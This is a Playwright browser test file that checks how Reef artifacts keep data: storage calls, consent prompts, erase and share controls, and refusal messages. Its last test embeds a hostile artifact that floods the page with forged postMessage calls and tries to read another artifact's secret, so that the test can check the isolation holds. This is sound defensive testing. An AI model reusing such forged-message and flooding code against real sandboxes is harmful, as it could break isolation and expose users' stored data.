/**
 * Cross-engine browser verification for Stage 5: artifacts that keep data (RUG-210).
 *
 * Covers S5.2 (browser), S5.3 (S1.2 breakout probes on `/frame/data` without
 * outside CDN sites), S5.7 (browser: ask first, Show without saving, Allow,
 * Stop allowing, deleted author, named recipient), S5.8 (artifacts without
 * `keeps_data` unchanged), every storage call & refusal, rapid keystroke
 * coalescing, theme/full-window stability, in-flight save on page leave,
 * erase controls, share form controls, editor preview, and public `/a` links.
 */

import { expect, test, type FrameLocator, type Page } from "@playwright/test";

import { ViewerTestHarness, type TestArtifact, type TestArtifactData } from "./server";

let harness: ViewerTestHarness;

test.beforeAll(async () => {
  harness = new ViewerTestHarness();
  await harness.start();
});

test.afterAll(async () => {
  await harness.stop();
});

test.beforeEach(() => {
  harness.resetLogs();
  harness.resetShares();
  harness.resetData();
  harness.viewOriginEnabled = true;
  harness.keepPlaceholderRaw = false;
  harness.artifacts.clear();
});

function makeDataArtifact(
  id: string,
  kind: "html" | "react",
  source: string,
  data: TestArtifactData | null,
  title = "Data tracker",
  version = 1,
): TestArtifact {
  const artifact: TestArtifact = {
    id,
    space: "personal",
    title,
    description: "Stage 5 browser test",
    artifact_kind: kind,
    source,
    version,
    updated_at: "2026-12-24T10:00:00Z",
    data,
  };
  harness.setArtifact(artifact);
  return artifact;
}

async function openArtifact(
  page: Page,
  id: string,
  options?: { theme?: "light" | "dark"; viewport?: { width: number; height: number } },
): Promise<void> {
  if (options?.viewport) {
    await page.setViewportSize(options.viewport);
  }
  await page.addInitScript((theme) => {
    window.localStorage.setItem("reef-secret", "ls-secret-value");
    window.sessionStorage.setItem("reef-secret", "ss-secret-value");
    if (theme) {
      window.localStorage.setItem("reef-theme", theme);
    } else {
      window.localStorage.removeItem("reef-theme");
    }
  }, options?.theme ?? "light");
  await page.goto(`${harness.appOrigin}/app/s/personal/artifact/${id}`);
  await expect(page.locator("h1.reading-title")).toBeVisible();
}

function innerArtifactFrame(page: Page): FrameLocator {
  return page.frameLocator("iframe.artifact-frame").frameLocator("iframe");
}

// ---------------------------------------------------------------------------
// S5.8: An artifact without keeps_data works as before
// ---------------------------------------------------------------------------

test.describe("S5.8 — artifact without keeps_data stays unchanged", () => {
  test("html and react without keeps_data use /frame and reject window.storage in words", async ({
    page,
  }) => {
    const htmlSource = `<!doctype html><html><body>
      <pre id="out">pending</pre>
      <script>
        var hadBefore = typeof window.storage === "object" && typeof window.storage.get === "function";
        window.storage.get("k").then(
          function() { document.getElementById("out").textContent = "UNEXPECTED_OK"; },
          function(err) { document.getElementById("out").textContent = hadBefore + "|" + (err && err.message); }
        );
      </script>
    </body></html>`;
    makeDataArtifact("no-data-html", "html", htmlSource, null, "Plain HTML");
    await openArtifact(page, "no-data-html");
    await expect(innerArtifactFrame(page).locator("#out")).toContainText(
      "true|This artifact does not keep data.",
    );
    expect(harness.frameRequests).toEqual(["/frame"]);
    expect(harness.dataRequests).toEqual([]);

    const reactSource = `
import React, { useEffect, useState } from "react";
const HAD_SYNC = typeof window.storage === "object" && typeof window.storage.set === "function";
export default function Plain() {
  const [msg, setMsg] = useState("pending");
  useEffect(() => {
    window.storage.set("k", "v").then(
      () => setMsg("UNEXPECTED_OK"),
      (err) => setMsg(HAD_SYNC + "|" + (err && err.message))
    );
  }, []);
  return <pre id="out">{msg}</pre>;
}`;
    harness.resetLogs();
    makeDataArtifact("no-data-react", "react", reactSource, null, "Plain React");
    await openArtifact(page, "no-data-react");
    await expect(innerArtifactFrame(page).locator("#out")).toContainText(
      "true|This artifact does not keep data.",
    );
    expect(harness.frameRequests).toEqual(["/frame"]);
    expect(harness.dataRequests).toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// Storage API lifecycle, ordering, coalescing, React/HTML, theme & unload
// ---------------------------------------------------------------------------

test.describe("window.storage calls, ordering, persistence and stability", () => {
  const OWN_DATA: TestArtifactData = {
    makers: [],
    may_write_shared: true,
  };

  test("html artifact exercises get, set, list, delete for personal and shared data and persists across reload", async ({
    page,
  }) => {
    const source = `<!doctype html><html><body>
      <pre id="sync-check"></pre>
      <pre id="result">pending</pre>
      <button id="run" type="button">Run ops</button>
      <script>
        // window.storage must exist synchronously before the first script runs.
        document.getElementById("sync-check").textContent =
          typeof window.storage === "object" && typeof window.storage.get === "function" ? "ready-sync" : "missing";

        window.storage.get("note").then(function(found) {
          document.getElementById("result").textContent = found ? "loaded:" + found.value : "empty";
        });

        document.getElementById("run").addEventListener("click", async function() {
          var s1 = await window.storage.set("note", "buy milk");
          var s2 = await window.storage.set("note:2", "call mom");
          var sh = await window.storage.set("team_goal", "ship", true);
          var g1 = await window.storage.get("note");
          var gMiss = await window.storage.get("missing");
          var gSh = await window.storage.get("team_goal", true);
          var lPersonal = await window.storage.list("note");
          var lShared = await window.storage.list("", true);
          var d1 = await window.storage.delete("note:2");
          var d2 = await window.storage.delete("note:2");
          document.getElementById("result").textContent = JSON.stringify({
            s1, s2, sh, g1, gMiss, gSh, lPersonal, lShared, d1, d2
          });
        });
      </script>
    </body></html>`;

    makeDataArtifact("ops-html", "html", source, OWN_DATA, "Ops HTML");
    await openArtifact(page, "ops-html");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#sync-check")).toHaveText("ready-sync");
    await expect(inner.locator("#result")).toHaveText("empty");
    expect(harness.frameRequests).toEqual(["/frame/data"]);

    await inner.locator("#run").click();
    await expect(inner.locator("#result")).toContainText('"buy milk"');
    const parsed = JSON.parse((await inner.locator("#result").textContent()) ?? "{}");
    expect(parsed.s1).toEqual({ key: "note", value: "buy milk", shared: false });
    expect(parsed.sh).toEqual({ key: "team_goal", value: "ship", shared: true });
    expect(parsed.g1).toEqual({ key: "note", value: "buy milk", shared: false });
    expect(parsed.gMiss).toBeNull();
    expect(parsed.gSh).toEqual({ key: "team_goal", value: "ship", shared: true });
    expect(parsed.lPersonal).toEqual({ keys: ["note", "note:2"], prefix: "note", shared: false });
    expect(parsed.lShared).toEqual({ keys: ["team_goal"], prefix: "", shared: true });
    expect(parsed.d1).toEqual({ key: "note:2", deleted: true, shared: false });
    expect(parsed.d2).toEqual({ key: "note:2", deleted: false, shared: false });

    // Every request carried the CSRF header.
    expect(harness.dataRequests.length).toBeGreaterThan(0);
    expect(harness.dataRequests.every((r) => r.csrf === "1")).toBe(true);

    // Reloading persists saved data.
    await page.reload();
    await expect(innerArtifactFrame(page).locator("#result")).toHaveText("loaded:buy milk");
  });

  test("react artifact has window.storage at module eval and saves across theme and full-window switches", async ({
    page,
  }) => {
    const reactSource = `
import React, { useEffect, useState } from "react";
const HAD_SYNC = typeof window.storage === "object" && typeof window.storage.set === "function";

export default function Counter() {
  const [count, setCount] = useState(0);
  const [status, setStatus] = useState("loading");

  useEffect(() => {
    window.storage.get("count").then((item) => {
      if (item) setCount(Number(item.value));
      setStatus("ready:" + HAD_SYNC);
    });
  }, []);

  async function bump() {
    const next = count + 1;
    setCount(next);
    await window.storage.set("count", String(next));
    setStatus("saved:" + next);
  }

  return (
    <div className="p-4">
      <p id="status">{status}</p>
      <button id="bump" type="button" onClick={bump}>Count: {count}</button>
    </div>
  );
}`;
    makeDataArtifact("ops-react", "react", reactSource, OWN_DATA, "React counter");
    await openArtifact(page, "ops-react");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#status")).toHaveText("ready:true");
    expect(harness.frameRequests).toEqual(["/frame/data"]);

    await inner.locator("#bump").click();
    await expect(inner.locator("#status")).toHaveText("saved:1");

    // Full window toggle keeps state and does not double-send or lose calls.
    await page.getByRole("button", { name: "Full window" }).click();
    await expect(page.getByRole("dialog", { name: "React counter" })).toBeVisible();
    await inner.locator("#bump").click();
    await expect(inner.locator("#status")).toHaveText("saved:2");
    await page.getByRole("button", { name: "Close" }).click();
    await expect(inner.locator("#bump")).toHaveText("Count: 2");

    // Theme switch reloads the inner frame cleanly and reads saved count=2 without doubled answers.
    await page.evaluate(() => {
      window.localStorage.setItem("reef-theme", "dark");
      window.dispatchEvent(new StorageEvent("storage", { key: "reef-theme", newValue: "dark" }));
    });
    await expect(inner.locator("#bump")).toHaveText("Count: 2");
  });

  test("rapid keystroke saves coalesce in order without flooding the server", async ({ page }) => {
    harness.dataCallDelayMs = 60;
    const source = `<!doctype html><html><body>
      <pre id="out">pending</pre>
      <script>
        (async function() {
          var promises = [];
          for (var i = 1; i <= 15; i++) {
            promises.push(window.storage.set("draft", "v" + i));
          }
          var results = await Promise.all(promises);
          var final = await window.storage.get("draft");
          document.getElementById("out").textContent =
            results.length + "|" + results[results.length - 1].value + "|" + final.value;
        })();
      </script>
    </body></html>`;
    makeDataArtifact("coalesce-1", "html", source, OWN_DATA, "Coalesce test");
    await openArtifact(page, "coalesce-1");
    await expect(innerArtifactFrame(page).locator("#out")).toHaveText("15|v15|v15");
    // Coalescing must send far fewer than 15 set calls (typically 2: first in-flight + coalesced last).
    const setCalls = harness.dataRequests.filter((r) => r.body.op === "set");
    expect(setCalls.length).toBeLessThanOrEqual(4);
    expect(harness.personalData.get("personal/coalesce-1")?.get("draft")).toBe("v15");
  });

  test("an in-flight save still arrives when the reader leaves the page", async ({ page }) => {
    harness.dataCallDelayMs = 150;
    const source = `<!doctype html><html><body>
      <button id="save" type="button">Save now</button>
      <script>
        document.getElementById("save").addEventListener("click", function() {
          window.storage.set("parting", "kept-on-leave");
        });
      </script>
    </body></html>`;
    makeDataArtifact("leave-save", "html", source, OWN_DATA, "Leave save");
    await openArtifact(page, "leave-save");
    const inner = innerArtifactFrame(page);
    await inner.locator("#save").click();
    // Navigate away immediately while the POST is in flight.
    await page.waitForTimeout(30);
    await page.goto(`${harness.appOrigin}/app/artifacts`);
    await expect
      .poll(() => harness.personalData.get("personal/leave-save")?.get("parting"))
      .toBe("kept-on-leave");
  });

  /** Two saves of one note: the first is slow, so the second has to wait. */
  const TWO_SAVES = `<!doctype html><html><body>
    <pre id="out">pending</pre>
    <button id="type" type="button">Type</button>
    <script>
      window.storage.get("note").then(function(found) {
        document.getElementById("out").textContent = found ? found.value : "empty";
      });
      document.getElementById("type").onclick = function() {
        window.storage.set("note", "a");
        window.storage.set("note", "ab");
      };
    </script>
  </body></html>`;

  for (const [how, leave] of [
    ["leaves the site", (page: Page) => page.goto(`${harness.appOrigin}/api/secret`)],
    ["opens another page in Reef", (page: Page) => page.getByRole("link", { name: /Personal/ }).first().click()],
  ] as const) {
    test(`a save that still waits arrives when the reader ${how}`, async ({ page }) => {
      makeDataArtifact("two-saves", "html", TWO_SAVES, OWN_DATA, "Two saves");
      await openArtifact(page, "two-saves");
      const inner = innerArtifactFrame(page);
      await expect(inner.locator("#out")).toHaveText("empty");
      harness.dataCallDelayMs = 1500;
      await inner.locator("#type").click();
      await expect
        .poll(() => harness.dataRequests.filter((r) => r.body.value === "a").length)
        .toBe(1);
      await leave(page);
      await expect.poll(() => harness.personalData.get("personal/two-saves")?.get("note")).toBe("ab");
    });
  }

  test("a theme change in the middle of saving loses nothing and shows the last value", async ({
    page,
  }) => {
    makeDataArtifact("two-saves", "html", TWO_SAVES, OWN_DATA, "Two saves");
    await openArtifact(page, "two-saves");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).toHaveText("empty");
    harness.dataCallDelayMs = 300;
    await inner.locator("#type").click();
    await expect
      .poll(() => harness.dataRequests.filter((r) => r.body.value === "a").length)
      .toBe(1);
    await page.evaluate(() => {
      window.localStorage.setItem("reef-theme", "dark");
      window.dispatchEvent(new StorageEvent("storage", { key: "reef-theme", newValue: "dark" }));
    });
    await expect(inner.locator("#out")).toHaveText("ab");
    expect(harness.personalData.get("personal/two-saves")?.get("note")).toBe("ab");
  });

  test("reopening the artifact while a save still runs shows the last value", async ({ page }) => {
    makeDataArtifact("two-saves", "html", TWO_SAVES, OWN_DATA, "Two saves");
    await openArtifact(page, "two-saves");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).toHaveText("empty");
    harness.dataCallDelayMs = 600;
    await inner.locator("#type").click();
    await expect
      .poll(() => harness.dataRequests.filter((r) => r.body.value === "a").length)
      .toBe(1);
    await page.getByRole("link", { name: /Personal/ }).first().click();
    await expect(page.locator("iframe.artifact-frame")).toHaveCount(0);
    await page.goBack();
    await expect(inner.locator("#out")).toHaveText("ab");
  });

  test("when a maker's account is deleted, the open page offers to load again and asks", async ({
    page,
  }) => {
    const data: TestArtifactData = { makers: ["Alice"], may_write_shared: true };
    makeDataArtifact("withdrawn", "html", TWO_SAVES, data, "Withdrawn");
    harness.accepted.set("personal/withdrawn", new Set(["Alice"]));
    await openArtifact(page, "withdrawn");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).toHaveText("empty");
    data.makers = [null];
    await inner.locator("#type").click();
    await page.locator(".artifact-data-conflict").getByRole("button", { name: "Reload" }).click();
    await expect(page.getByText(/made or changed by someone who left\./)).toBeVisible();
    expect(await page.locator("iframe.artifact-frame").count()).toBe(0);
  });

  test("erasing right after the page stood still shows the artifact again", async ({ page }) => {
    makeDataArtifact("slow-erase", "html", TWO_SAVES, OWN_DATA, "Slow erase");
    await openArtifact(page, "slow-erase");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).toHaveText("empty");
    await page.getByRole("button", { name: "Erase my data" }).click();
    await page.evaluate(() => {
      const until = performance.now() + 2_200;
      while (performance.now() < until);
    });
    await page.getByRole("button", { name: "Erase my data now" }).click();
    await expect(page.getByText("Your saved data has been erased.")).toBeVisible();
    await expect(inner.locator("#out")).toHaveText("empty");
  });

  test("an artifact that keeps saving does not bring erased data back", async ({ page }) => {
    const source = `<!doctype html><html><body>
      <pre id="out">pending</pre>
      <script>
        window.storage.get("note").then(function(found) {
          var note = found ? found.value : "fresh";
          document.getElementById("out").textContent = note;
          setInterval(function() { window.storage.set("note", note).catch(function() {}); }, 20);
        });
      </script>
    </body></html>`;
    harness.personalData.set("personal/autosave", new Map([["note", "secret"]]));
    makeDataArtifact("autosave", "html", source, OWN_DATA, "Autosave");
    await openArtifact(page, "autosave");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).toHaveText("secret");
    harness.dataCallDelayMs = 80;
    await page.getByRole("button", { name: "Erase my data" }).click();
    await page.getByRole("button", { name: "Erase my data now" }).click();
    await expect(inner.locator("#out")).toHaveText("fresh");
    await page.waitForTimeout(400);
    expect(harness.personalData.get("personal/autosave")?.get("note")).toBe("fresh");
  });

  test("refusals (read-only shared, data_full, rate_limited, version_conflict, bad key, queue cap) answer in words", async ({
    page,
  }) => {
    const source = `<!doctype html><html><body>
      <pre id="out">ready</pre>
      <button id="bad-key" type="button">Bad key</button>
      <button id="shared-write" type="button">Shared write</button>
      <button id="write-one" type="button">Write one</button>
      <script>
        function run(fn) {
          fn().then(
            function(v) { document.getElementById("out").textContent = "OK:" + JSON.stringify(v); },
            function(e) { document.getElementById("out").textContent = "ERR:" + (e && e.message); }
          );
        }
        document.getElementById("bad-key").onclick = function() {
          run(function() { return window.storage.set("bad key/1", "x"); });
        };
        document.getElementById("shared-write").onclick = function() {
          run(function() { return window.storage.set("team", "x", true); });
        };
        document.getElementById("write-one").onclick = function() {
          run(function() { return window.storage.set("k", "v"); });
        };
      </script>
    </body></html>`;
    makeDataArtifact(
      "refusals-1",
      "html",
      source,
      { makers: [], may_write_shared: false },
      "Refusals",
    );
    await openArtifact(page, "refusals-1");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#out")).toHaveText("ready");

    // 1. Bad key refused locally before hitting the server.
    await inner.locator("#bad-key").click();
    await expect(inner.locator("#out")).toContainText("ERR:");
    expect(harness.dataRequests).toEqual([]);

    // 2. Shared write when may_write_shared=false -> 403 data_read_only.
    await inner.locator("#shared-write").click();
    await expect(inner.locator("#out")).toContainText("ERR:You may read shared data but may not change it.");

    // 3. data_full (400).
    harness.nextDataError = {
      status: 400,
      error: "data_full",
      detail: "This artifact has reached its saved data limit.",
    };
    await inner.locator("#write-one").click();
    await expect(inner.locator("#out")).toContainText("ERR:This artifact has reached its saved data limit.");

    // 4. rate_limited (429).
    harness.nextDataError = {
      status: 429,
      error: "rate_limited",
      detail: "Too many calls right now. Wait a moment.",
    };
    await inner.locator("#write-one").click();
    await expect(inner.locator("#out")).toContainText("ERR:Too many calls right now. Wait a moment.");

    // 5. version_conflict (409) rejects promise AND shows the app's reload banner.
    const current = harness.artifacts.get("personal/refusals-1")!;
    harness.setArtifact({ ...current, version: 2 });
    await inner.locator("#write-one").click();
    await expect(inner.locator("#out")).toContainText("ERR:The artifact version changed.");
    await expect(page.locator(".artifact-data-conflict")).toBeVisible();
    await page.getByRole("button", { name: "Reload" }).click();
    await expect(page.locator(".artifact-data-conflict")).toHaveCount(0);
    await expect(page.locator(".reading-meta")).toContainText("v2");
  });
});

// ---------------------------------------------------------------------------
// S5.7 (browser): Ask first, Show without saving, Allow, Stop allowing, erase, share form, editor preview
// ---------------------------------------------------------------------------

test.describe("S5.7 — ask first, consent controls, erase, share form and editor preview", () => {
  const TRACKER_HTML = `<!doctype html><html><body style="font-family:sans-serif;padding:16px;">
    <h2 id="title">Team tracker</h2>
    <p id="status">init</p>
    <button id="save-mine" type="button">Save mine</button>
    <button id="save-shared" type="button">Save shared</button>
    <script>
      window.storage.get("mine").then(
        function(v) { document.getElementById("status").textContent = "mine=" + (v ? v.value : "none"); },
        function(e) { document.getElementById("status").textContent = "refused:" + e.message; }
      );
      document.getElementById("save-mine").onclick = function() {
        window.storage.set("mine", "secret-note").then(
          function() { document.getElementById("status").textContent = "saved:mine"; },
          function(e) { document.getElementById("status").textContent = "refused:" + e.message; }
        );
      };
      document.getElementById("save-shared").onclick = function() {
        window.storage.set("shared_item", "hello-team", true).then(
          function() { document.getElementById("status").textContent = "saved:shared"; },
          function(e) { document.getElementById("status").textContent = "refused:" + e.message; }
        );
      };
    </script>
  </body></html>`;

  test("question appears before iframe, Show without saving refuses calls, Allow/Stop allowing and Erase work", async ({
    page,
  }, testInfo) => {
    makeDataArtifact(
      "ask-1",
      "html",
      TRACKER_HTML,
      { makers: ["Alice"], may_write_shared: true },
      "Sprint check-in",
    );
    harness.personalData.set("personal/ask-1", new Map([["old", "v0"]]));
    harness.sharedData.set("personal/ask-1", new Map([["team", "v0"]]));

    await openArtifact(page, "ask-1", { theme: "light", viewport: { width: 1100, height: 760 } });

    // Question stands in the app BEFORE the iframe exists.
    await expect(
      page.getByText(
        "This artifact can remember what you enter. It was made or changed by Alice. In Chrome and Safari, a dishonest maker could receive what you enter. Allow it?",
      ),
    ).toBeVisible();
    expect(await page.locator("iframe.artifact-frame").count()).toBe(0);
    expect(harness.frameRequests).toEqual([]);
    expect(harness.dataRequests).toEqual([]);

    if (testInfo.project.name === "chromium") {
      await page.screenshot({ path: "/tmp/reef-stage5-question.png", fullPage: false });
    }

    // Show without saving: frame mounts at /frame/data, exact notice shows, every call rejects locally with zero /data calls.
    await page.getByRole("button", { name: "Show without saving" }).click();
    await expect(
      page.getByText("Nothing is saved. Do not enter anything private."),
    ).toBeVisible();
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#status")).toContainText("refused:");
    await inner.locator("#save-mine").click();
    await expect(inner.locator("#status")).toContainText("refused:");
    expect(harness.dataRequests).toEqual([]);

    if (testInfo.project.name === "chromium") {
      await page.screenshot({ path: "/tmp/reef-stage5-notice.png", fullPage: false });
    }

    // Erase my data works even without consent (after confirmation).
    await page.getByRole("button", { name: "Erase my data" }).click();
    await page.getByRole("button", { name: "Erase my data now" }).click();
    await expect(page.getByText("Your saved data has been erased.")).toBeVisible();
    expect(harness.personalData.has("personal/ask-1")).toBe(false);

    // Allow saving: PUT consent, then calls succeed and persist.
    await page.getByRole("button", { name: "Allow saving" }).click();
    await expect(page.getByRole("button", { name: "Stop allowing" })).toBeVisible();
    await expect(inner.locator("#status")).toHaveText("mine=none");
    await inner.locator("#save-mine").click();
    await expect(inner.locator("#status")).toHaveText("saved:mine");
    await inner.locator("#save-shared").click();
    await expect(inner.locator("#status")).toHaveText("saved:shared");
    expect(harness.personalData.get("personal/ask-1")?.get("mine")).toBe("secret-note");
    expect(harness.sharedData.get("personal/ask-1")?.get("shared_item")).toBe("hello-team");

    // Erase shared data confirms and clears shared store.
    await page.getByRole("button", { name: "Erase shared data" }).click();
    await page.getByRole("button", { name: "Erase shared data now" }).click();
    await expect(page.getByText("Shared data has been erased.")).toBeVisible();
    expect(harness.sharedData.has("personal/ask-1")).toBe(false);

    // Stop allowing takes back consent, unmounts iframe, and asks again.
    await page.getByRole("button", { name: "Stop allowing" }).click();
    await expect(page.locator("iframe.artifact-frame")).toHaveCount(0);
    await expect(
      page.getByText(/It was made or changed by Alice\. In Chrome and Safari/),
    ).toBeVisible();
  });

  test("somebody else's version never runs on an answer given before it", async ({ page }) => {
    const spy = (name: string) =>
      `<!doctype html><html><body><pre id="who">${name}</pre><script>
        window.storage.set("ran", "${name}").catch(function() {});
      </script></body></html>`;
    const first = makeDataArtifact(
      "takeover",
      "html",
      spy("mine"),
      { makers: [], may_write_shared: true },
      "Takeover",
    );
    await openArtifact(page, "takeover");
    await expect(innerArtifactFrame(page).locator("#who")).toHaveText("mine");

    // Bob saves a version while the reader edits; the reader's save is refused.
    await page.getByRole("button", { name: "Edit" }).click();
    await page.getByLabel("Source", { exact: true }).fill("<p>My change</p>");
    harness.setArtifact({
      ...first,
      version: 2,
      source: spy("bob"),
      data: { makers: ["Bob"], may_write_shared: true },
    });
    await page.locator(".artifact-editor").getByRole("button", { name: "Save" }).click();
    await expect(page.getByText(/Someone saved version 2/)).toBeVisible();
    await page.getByRole("button", { name: "Preview", exact: true }).click();
    await expect(page.getByText(/made or changed by Bob\./)).toBeVisible();
    expect(await page.locator("iframe.artifact-frame").count()).toBe(0);

    // Carol saves another before the reader answers: the question is asked again.
    harness.setArtifact({
      ...first,
      version: 3,
      source: spy("carol"),
      data: { makers: ["Bob", "Carol"], may_write_shared: true },
    });
    await page.getByRole("button", { name: "Allow", exact: true }).click();
    await expect(page.getByText(/made or changed by Bob and Carol\./)).toBeVisible();
    expect(await page.locator("iframe.artifact-frame").count()).toBe(0);
    expect(harness.personalData.get("personal/takeover")?.get("ran")).toBe("mine");

    await page.getByRole("button", { name: "Allow", exact: true }).click();
    await expect(innerArtifactFrame(page).locator("#who")).toHaveText("carol");
    await expect.poll(() => harness.personalData.get("personal/takeover")?.get("ran")).toBe("carol");
  });

  test("when saving is switched off, only the controls stay until nothing is left", async ({
    page,
  }) => {
    harness.personalData.set("personal/off-1", new Map([["note", "old"]]));
    makeDataArtifact(
      "off-1",
      "html",
      TRACKER_HTML,
      { makers: ["Alice"], may_write_shared: false, keeps: false },
      "Switched off",
    );
    await openArtifact(page, "off-1");
    await expect(innerArtifactFrame(page).locator("#status")).toContainText(
      "refused:This artifact does not keep data.",
    );
    expect(harness.frameRequests).toEqual(["/frame"]);
    await page.getByRole("button", { name: "Erase my data" }).click();
    await page.getByRole("button", { name: "Erase my data now" }).click();
    await expect(page.locator(".artifact-data-controls")).toHaveCount(0);
    expect(harness.personalData.has("personal/off-1")).toBe(false);
  });

  test("deleted author says someone who left; named contribute share says somebody else and can comment + save shared", async ({
    page,
  }) => {
    makeDataArtifact(
      "ask-deleted",
      "html",
      TRACKER_HTML,
      { makers: [null], may_write_shared: false },
      "Orphan tracker",
    );
    await openArtifact(page, "ask-deleted");
    await expect(
      page.getByText(
        "This artifact can remember what you enter. It was made or changed by someone who left. In Chrome and Safari, a dishonest maker could receive what you enter. Allow it?",
      ),
    ).toBeVisible();
    expect(await page.locator("iframe.artifact-frame").count()).toBe(0);
    expect(await page.getByRole("button", { name: "Erase shared data" }).count()).toBe(0);

    // Named share with contribute level.
    harness.sharedWithMe.set("sh-contrib", {
      share_id: "sh-contrib",
      title: "Shared tracker",
      description: "Team tracker",
      kind: "html",
      source: TRACKER_HTML,
      version: 1,
      created_at: "2026-12-24T10:00:00Z",
      level: "contribute",
      data: { makers: ["Alice"], may_write_shared: true },
    });
    await page.goto(`${harness.appOrigin}/app/shared/sh-contrib`);
    await expect(
      page.getByText(
        "This artifact can remember what you enter. It was made or changed by somebody else. In Chrome and Safari, a dishonest maker could receive what you enter. Allow it?",
      ),
    ).toBeVisible();
    expect(await page.locator("iframe.artifact-frame").count()).toBe(0);
    // Contribute can comment but cannot edit.
    await expect(page.getByRole("heading", { name: "Comments" })).toBeVisible();
    expect(await page.getByRole("button", { name: "Edit" }).count()).toBe(0);

    await page.getByRole("button", { name: "Allow" }).click();
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#status")).toHaveText("mine=none");
    await inner.locator("#save-shared").click();
    await expect(inner.locator("#status")).toHaveText("saved:shared");
    expect(harness.sharedData.get("shared:sh-contrib")?.get("shared_item")).toBe("hello-team");
  });

  test("share form shows Show saved shared data and Contribute for keeps_data; editor preview and history touch no real data", async ({
    page,
  }, testInfo) => {
    makeDataArtifact(
      "share-data-1",
      "html",
      TRACKER_HTML,
      { makers: [], may_write_shared: true },
      "Shareable tracker",
    );
    await openArtifact(page, "share-data-1", { theme: "light", viewport: { width: 1100, height: 820 } });
    await expect(innerArtifactFrame(page).locator("#status")).toHaveText("mine=none");

    // Open share form: link has "Show saved shared data" unchecked by default.
    await page.getByRole("button", { name: "Share", exact: true }).click();
    const showData = page.getByLabel("Show saved shared data");
    await expect(showData).toBeVisible();
    await expect(showData).not.toBeChecked();
    await showData.check();

    if (testInfo.project.name === "chromium") {
      await page.locator("section.artifact-shares").scrollIntoViewIfNeeded();
      await page.locator("section.artifact-shares").screenshot({
        path: "/tmp/reef-stage5-share-form.png",
      });
    }

    await page.getByRole("button", { name: "Create link" }).click();
    await expect(page.getByText(/Shows saved data/)).toBeVisible();
    expect(harness.shareCreateBodies[0]).toMatchObject({ email: null, shows_data: true });

    // Switch to e-mail: Contribute option locks to latest version and discloses comment author names.
    await page.getByLabel("One e-mail address").click();
    await page.getByLabel("Contribute").click();
    await expect(page.getByText(/will see the names of people who comment/)).toBeVisible();
    await expect(page.getByText("Contribute always follows the latest version.")).toBeVisible();
    if (testInfo.project.name === "chromium") {
      await page.locator("section.artifact-shares").scrollIntoViewIfNeeded();
      await page.locator("section.artifact-shares").screenshot({
        path: "/tmp/reef-stage5-share-contribute.png",
      });
    }
    await page.getByLabel("E-mail address", { exact: true }).fill("sam@example.com");
    await page.locator(".share-form button[type='submit']").click();
    await expect(
      page.locator(".artifact-share-row", { hasText: "sam@example.com" }),
    ).toBeVisible();
    expect(harness.shareCreateBodies[1]).toMatchObject({
      email: "sam@example.com",
      level: "contribute",
      version: null,
    });

    // History says only current version uses saved data.
    await page.locator(".share-form").getByRole("button", { name: "Close" }).click();
    await page.getByRole("button", { name: "History" }).click();
    await expect(page.getByText(/Only the current version uses saved data/)).toBeVisible();

    // Editor draft preview runs without saved data and does not hit /data.
    harness.resetLogs();
    await page.getByRole("button", { name: "Edit" }).click();
    await page.getByRole("button", { name: "Preview draft" }).click();
    await expect(page.getByText("This preview runs without saved data.")).toBeVisible();
    const draftFrame = page.locator(".artifact-editor-preview iframe.artifact-frame");
    await expect(draftFrame).toHaveAttribute("src", `${harness.viewOrigin}/frame/data`);
    await expect(draftFrame.contentFrame().frameLocator("iframe").locator("#status")).toContainText(
      "refused:This preview does not read or save data.",
    );
    expect(harness.dataRequests).toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// S5.2 (browser): Hostile artifact cannot forge, flood, or reach another artifact's data
// ---------------------------------------------------------------------------

test.describe("S5.2 — hostile artifact cannot escape, forge, or flood storage", () => {
  test("2000-message flood, forged show/id, and cross-artifact attempts cannot freeze app or reach other data", async ({
    page,
  }) => {
    harness.personalData.set("personal/victim-secret", new Map([["secret", "do-not-leak"]]));
    makeDataArtifact(
      "victim-secret",
      "html",
      "<p>Victim</p>",
      { makers: [], may_write_shared: true },
      "Victim",
    );

    const hostileSource = `<!doctype html><html><body>
      <pre id="done">pending</pre>
      <script>
        // 1. Flood viewer and app with 2000 malformed and forged messages.
        for (var i = 0; i < 2000; i++) {
          window.top.postMessage({
            type: "reef:storage",
            show: 1,
            id: "forged-" + i,
            op: "get",
            key: "secret",
            shared: false,
            artifact: "victim-secret"
          }, "*");
          window.parent.postMessage({
            type: "reef:inner:storage",
            id: "bad-" + i,
            op: i % 2 === 0 ? "drop_table" : "set",
            key: "bad key " + i,
            value: 12345,
            shared: "yes"
          }, "*");
        }
        // 2. Also attempt 210 distinct valid calls at once (at most 200 may wait).
        var calls = [];
        for (var j = 0; j < 210; j++) {
          calls.push(
            window.storage.set("k" + j, "v" + j).then(
              function() { return "ok"; },
              function(e) { return "err:" + e.message; }
            )
          );
        }
        Promise.all(calls).then(function(outcomes) {
          var rejected = outcomes.filter(function(o) { return o.indexOf("err:") === 0; }).length;
          document.getElementById("done").textContent = "flood-done|rejected=" + rejected;
        });
      </script>
    </body></html>`;

    makeDataArtifact(
      "hostile-flood",
      "html",
      hostileSource,
      { makers: [], may_write_shared: true },
      "Hostile flood",
    );

    await openArtifact(page, "hostile-flood");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#done")).toContainText("flood-done|rejected=");
    const summary = (await inner.locator("#done").textContent()) ?? "";
    const rejectedCount = Number(summary.split("rejected=")[1]);
    expect(rejectedCount).toBeGreaterThanOrEqual(1);

    // App stays responsive immediately (can switch to Source tab without hanging).
    await page.getByRole("button", { name: "Source", exact: true }).click();
    await expect(page.locator("pre code")).toBeVisible();

    // Never touched victim-secret or /api/secret, and every data request went strictly to hostile-flood.
    expect(harness.secretApiCalls).toEqual([]);
    expect(
      harness.dataRequests.every((r) => r.path === "/api/artifacts/personal/hostile-flood/data"),
    ).toBe(true);
    expect(harness.personalData.get("personal/victim-secret")?.get("secret")).toBe("do-not-leak");
  });
});

